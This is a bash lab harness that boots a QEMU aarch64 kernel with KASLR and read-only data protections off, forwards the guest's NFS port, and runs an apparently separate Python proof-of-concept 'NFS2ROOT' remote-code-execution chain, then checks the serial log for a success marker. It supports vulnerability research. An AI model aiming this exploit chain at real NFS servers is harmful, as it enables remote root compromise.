#!/bin/bash
# Boot the instrumented lab kernel, run the NFS2ROOT RCE chain, and show proof.
# LAB ONLY.
set -uo pipefail

DIR="$(cd "$(dirname "$0")/.." && pwd)"
OUT="$DIR/lab/out"
IMAGE="${IMAGE:-$OUT/Image-inst}"
INITRD="${INITRD:-$OUT/initramfs.cpio.gz}"
SYSMAP="${SYSMAP:-$OUT/System.map-inst}"
SERIAL="${SERIAL:-$OUT/qemu-rce-serial.log}"
HOST_PORT="${HOST_PORT:-12049}"
BOOT_TIMEOUT="${BOOT_TIMEOUT:-300}"

for f in "$IMAGE" "$INITRD" "$SYSMAP"; do
    [ -f "$f" ] || { echo "[!] missing $f" >&2; exit 1; }
done

: > "$SERIAL"
echo "[*] booting instrumented kernel $IMAGE"
qemu-system-aarch64 \
    -M virt -cpu max -m 2048 -smp 1 \
    -kernel "$IMAGE" -initrd "$INITRD" \
    -append "console=ttyAMA0 rdinit=/init nokaslr rodata=off" \
    -netdev "user,id=n0,hostfwd=tcp:127.0.0.1:${HOST_PORT}-:2049" \
    -device virtio-net-device,netdev=n0 \
    -display none -monitor none -serial "file:$SERIAL" &
QPID=$!
cleanup() { kill "$QPID" 2>/dev/null; wait "$QPID" 2>/dev/null; }
trap cleanup EXIT

echo "[*] waiting for nfsd..."
ready=0
for _ in $(seq 1 "$BOOT_TIMEOUT"); do
    if grep -q "NFSD READY" "$SERIAL" 2>/dev/null; then ready=1; break; fi
    kill -0 "$QPID" 2>/dev/null || break
    sleep 1
done
if [ "$ready" -ne 1 ]; then
    echo "[!] guest did not reach NFSD READY" >&2
    tail -80 "$SERIAL" >&2
    exit 2
fi
sed -n '/NFSD READY/,/======================/p' "$SERIAL"

echo
echo "[*] running RCE chain"
python3 "$DIR/poc/nfs2root_rce.py" 127.0.0.1 "$HOST_PORT" \
    --sysmap "$SYSMAP" --serial "$SERIAL" "$@"
rc=$?
sleep 1

echo
echo "=============== serial proof / tail ==============="
grep -a -n -B3 -A6 "NFS2ROOT-RCE-OK" "$SERIAL" || tail -60 "$SERIAL"
echo "==================================================="
echo "[*] full serial: $SERIAL"
exit "$rc"
